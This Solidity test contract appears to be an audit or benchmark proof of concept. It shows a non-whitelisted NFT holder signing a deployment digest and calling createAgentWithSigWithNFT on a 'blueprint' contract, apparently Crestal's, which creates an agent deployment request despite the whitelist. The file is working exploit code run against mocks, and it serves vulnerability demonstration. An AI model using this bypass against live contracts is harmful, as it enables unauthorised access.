// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_576_L01_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal signer;
    uint256 internal constant PK = 0xA11CE;

    function exploit() internal override {
        _impact("token_decimals", 18);

        signer = vm.addr(PK);
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(signer, 1);

        assertFalse(blueprint.isWhitelistUser(signer), "signer unexpectedly whitelisted");

        string memory base64Proposal = "proposal-data";
        string memory serverURL = "app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithSigWithNFT.selector,
            projectId,
            base64Proposal,
            address(0),
            serverURL,
            sig,
            1
        );

        bool ok = _bypass("nonWhitelistedSigCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(signer) != bytes32(0),
            "no deployment request created for non-whitelisted signer"
        );
    }
}
